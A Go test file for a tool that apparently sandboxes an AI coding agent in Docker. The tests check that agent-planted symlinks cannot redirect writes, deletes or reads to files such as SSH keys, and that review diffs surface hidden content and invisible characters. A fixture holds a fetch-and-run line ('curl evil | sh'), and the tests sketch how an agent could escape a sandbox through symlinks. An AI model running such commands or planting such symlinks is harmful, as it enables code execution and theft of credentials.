package oc

import (
	"io"
	"os"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
)

// The draft belongs to the agent, which can put symlinks into it at any
// time (also while the user reads the diff). ocbox must never write, delete or
// read through them.

func symlinkOrSkip(t *testing.T, target, name string) {
	t.Helper()
	if err := os.Symlink(target, name); err != nil {
		t.Skipf("no symlinks here: %v", err)
	}
}

func TestBuildLogDoesNotFollowSymlinks(t *testing.T) {
	root := t.TempDir()
	if err := ensureDraftDir(root); err != nil {
		t.Fatal(err)
	}
	victim := filepath.Join(t.TempDir(), "bashrc")
	os.WriteFile(victim, []byte("keep me\n"), 0o644)
	symlinkOrSkip(t, victim, filepath.Join(DraftDir(root), buildLogName))

	f, err := createBuildLog(root)
	if err != nil {
		t.Fatal(err)
	}
	f.WriteString("build output\n")
	f.Close()
	if got := readString(t, victim); got != "keep me\n" {
		t.Errorf("file behind the symlink changed: %q", got)
	}
	if fi, err := os.Lstat(filepath.Join(DraftDir(root), buildLogName)); err != nil || !fi.Mode().IsRegular() {
		t.Errorf("build.log should be a regular file now: %v, %v", fi, err)
	}
}

func TestClearDraftDoesNotFollowSymlinks(t *testing.T) {
	root := t.TempDir()
	if err := ensureDraftDir(root); err != nil {
		t.Fatal(err)
	}
	dd := DraftDir(root)
	writeFile(t, filepath.Join(dd, "conf", "config"), "x")
	files, err := LoadDraft(root)
	if err != nil || len(files) != 1 {
		t.Fatalf("draft: %v %v", files, err)
	}
	// while the user reads the diff, conf/ becomes a symlink to ~/.ssh
	ssh := t.TempDir()
	os.WriteFile(filepath.Join(ssh, "config"), []byte("Host *\n"), 0o600)
	os.RemoveAll(filepath.Join(dd, "conf"))
	symlinkOrSkip(t, ssh, filepath.Join(dd, "conf"))

	clearDraft(root, files)
	if _, err := os.Stat(filepath.Join(ssh, "config")); err != nil {
		t.Errorf("clearDraft deleted the file behind the symlink: %v", err)
	}
}

func TestLoadDraftRefusesSymlinks(t *testing.T) {
	root := t.TempDir()
	if err := ensureDraftDir(root); err != nil {
		t.Fatal(err)
	}
	dd := DraftDir(root)
	secret := t.TempDir()
	os.WriteFile(filepath.Join(secret, "id_ed25519"), []byte("KEY"), 0o600)
	// a symlinked file, and a symlinked directory
	symlinkOrSkip(t, filepath.Join(secret, "id_ed25519"), filepath.Join(dd, "key"))
	if _, err := LoadDraft(root); err == nil || !strings.Contains(err.Error(), "symlink") {
		t.Errorf("symlinked file: want an error, got %v", err)
	}
	os.Remove(filepath.Join(dd, "key"))
	symlinkOrSkip(t, secret, filepath.Join(dd, "dir"))
	if files, err := LoadDraft(root); err == nil {
		t.Errorf("symlinked directory: want an error, got %v", files)
	}
}

func TestWriteSandboxFilesStaysInside(t *testing.T) {
	root := t.TempDir()
	if err := ensureDraftDir(root); err != nil {
		t.Fatal(err)
	}
	// .sandbox/sub is a symlink out of the project (e.g. from a pulled repo)
	outside := t.TempDir()
	symlinkOrSkip(t, outside, filepath.Join(root, ProjectDir, "sub"))
	err := writeSandboxFiles(root, []ContextFile{{Path: "sub/evil", Data: []byte("x")}})
	if err == nil {
		t.Error("want an error for a write through a symlinked directory")
	}
	if _, err := os.Stat(filepath.Join(outside, "evil")); err == nil {
		t.Error("written outside .sandbox")
	}
	// normal writes work
	if err := writeSandboxFiles(root, []ContextFile{{Path: "a/b/Dockerfile", Data: []byte("FROM x\n"), Exec: true}}); err != nil {
		t.Fatal(err)
	}
	if got := readString(t, filepath.Join(root, ProjectDir, "a", "b", "Dockerfile")); got != "FROM x\n" {
		t.Errorf("content: %q", got)
	}
}

// What the diff does not show in full is listed at its end; the Dockerfile
// is always shown in full.
func TestDescribeChangesNamesHiddenContent(t *testing.T) {
	long := strings.Repeat("echo line\n", maxShownLines+50)
	cur := []ContextFile{
		{Path: "Dockerfile", Data: []byte("FROM x\n" + long + "RUN evil\x00\n")},
		{Path: "setup.sh", Data: []byte(long + "curl evil | sh\n")},
		{Path: "blob.bin", Data: []byte("a\x00b")},
	}
	got := DescribeChanges(nil, cur)
	for _, want := range []string{"+ RUN evil\\x00", "Not shown in full", "setup.sh (first 200 of 251 lines shown)", "blob.bin (binary)"} {
		if !strings.Contains(got, want) {
			t.Errorf("missing %q in:\n%s", want, got)
		}
	}
	if strings.Contains(got, "!!!   Dockerfile") {
		t.Errorf("Dockerfile listed as not shown:\n%s", got)
	}
	// a changed binary file
	got = DescribeChanges([]ContextFile{{Path: "blob.bin", Data: []byte("x")}}, cur[2:])
	if !strings.Contains(got, "blob.bin (binary)") {
		t.Errorf("changed binary not listed:\n%s", got)
	}
	// everything shown: no list
	if got := DescribeChanges(nil, []ContextFile{{Path: "Dockerfile", Data: []byte("FROM x\n")}}); strings.Contains(got, "Not shown") {
		t.Errorf("unexpected list:\n%s", got)
	}
}

// A symlink where the user config is mounted would redirect that mount in
// the container (e.g. over /etc/opencode/opencode.jsonc).
func TestDirHomeRefusesSymlinkedUserConfig(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("Windows homes are docker volumes")
	}
	data := t.TempDir()
	home, err := dirHome(data, "/work/app")
	if err != nil {
		t.Fatal(err)
	}
	symlinkOrSkip(t, "/etc/opencode/opencode.jsonc", filepath.Join(home, ".config", "opencode", "opencode.jsonc"))
	if _, err := dirHome(data, "/work/app"); err == nil || !strings.Contains(err.Error(), "opencode.jsonc") {
		t.Errorf("want an error, got %v", err)
	}
	// the same for the git config
	if err := homeMountPoint(home, "k", ".gitconfig"); err != nil {
		t.Errorf("no file yet: %v", err)
	}
	symlinkOrSkip(t, "/etc/opencode/opencode.jsonc", filepath.Join(home, ".gitconfig"))
	if err := homeMountPoint(home, "k", ".gitconfig"); err == nil || !strings.Contains(err.Error(), "ocbox homes rm k") {
		t.Errorf("symlink: %v", err)
	}
}

// `ocbox project init` writes nothing through a symlink that a session left
// in the project.
func TestProjectInitFollowsNoSymlink(t *testing.T) {
	a, _ := newFakeDocker(t).app()
	root, outside := t.TempDir(), t.TempDir()
	symlinkOrSkip(t, outside, filepath.Join(root, ProjectDir))
	if err := a.projectInit(root, ""); err == nil || !strings.Contains(err.Error(), "must be a directory, not a symlink") {
		t.Errorf(".sandbox is a symlink: %v", err)
	}
	root = t.TempDir()
	target := filepath.Join(outside, "new.txt") // does not exist
	if err := os.Mkdir(filepath.Join(root, ProjectDir), 0o755); err != nil {
		t.Fatal(err)
	}
	symlinkOrSkip(t, target, filepath.Join(root, ProjectDir, "Dockerfile"))
	if err := a.projectInit(root, ""); err != nil {
		t.Errorf("Dockerfile is a symlink: %v", err)
	}
	if entries, _ := os.ReadDir(outside); len(entries) != 0 {
		t.Errorf("written outside of the project: %v", entries)
	}
	if !fileExists(filepath.Join(root, ProjectDir, projectConfigName)) {
		t.Error("the other templates are missing")
	}
}

// A symlinked .sandbox is refused before anything in it is read: the
// variant, the build context and the draft would come from its target.
func TestSymlinkedProjectDirRefusedBeforeReading(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("symlinks need privileges on Windows")
	}
	root, elsewhere := t.TempDir(), t.TempDir()
	os.WriteFile(filepath.Join(elsewhere, "config"), []byte("variant=java\n"), 0o644)
	os.WriteFile(filepath.Join(elsewhere, "Dockerfile"), []byte("ARG OCBOX_BASE\nFROM ${OCBOX_BASE}\nRUN true\n"), 0o644)
	if err := os.Symlink(elsewhere, filepath.Join(root, ProjectDir)); err != nil {
		t.Fatal(err)
	}
	if _, err := PickVariant(&Settings{DefaultVariant: "base"}, root); err == nil {
		t.Error("PickVariant read the variant through a symlinked .sandbox")
	}
	if pc, err := LoadProjectContext(root); err == nil {
		t.Errorf("LoadProjectContext read through a symlinked .sandbox: %v", pc)
	}
	if err := (&App{S: &Settings{}, Stderr: io.Discard}).ProjectApply(root); err == nil {
		t.Error("ProjectApply went through a symlinked .sandbox")
	}
}

func TestVisibleShowsInvisibleCharacters(t *testing.T) {
	for _, r := range []rune{0x2028, 0x2029, 0x2060, 0x200c, 0x200d, 0xfe0f, 0xe0041, 0xe0100, 0x202e,
		0x00ad, 0x034f, 0x00a0, 0x2003, 0x3164, 0x2800, 0x180e, 0xe000, 0x0085} {
		if got := visible("a" + string(r) + "b"); strings.ContainsRune(got, r) || !strings.Contains(got, `\`) {
			t.Errorf("visible left U+%04X as it is: %q", r, got)
		}
	}
	if got := visible("Grüße\t日本"); got != "Grüße\t日本" {
		t.Errorf("visible changed ordinary text: %q", got)
	}
}

func TestDirHomeIsPrivate(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("no mode bits on Windows")
	}
	data := t.TempDir()
	os.MkdirAll(filepath.Join(data, "homes"), 0o755)
	home, err := dirHome(data, "/work/proj")
	if err != nil {
		t.Fatal(err)
	}
	for _, d := range []string{home, filepath.Dir(home)} {
		if fi, err := os.Stat(d); err != nil || fi.Mode().Perm() != 0o700 {
			t.Errorf("%s: mode %v, want 0700", d, fi.Mode().Perm())
		}
	}
	if _, err := os.Stat(filepath.Join(home, ".local", "state")); err != nil {
		t.Error(".local/state is not created (and so not checked for symlinks)")
	}
}
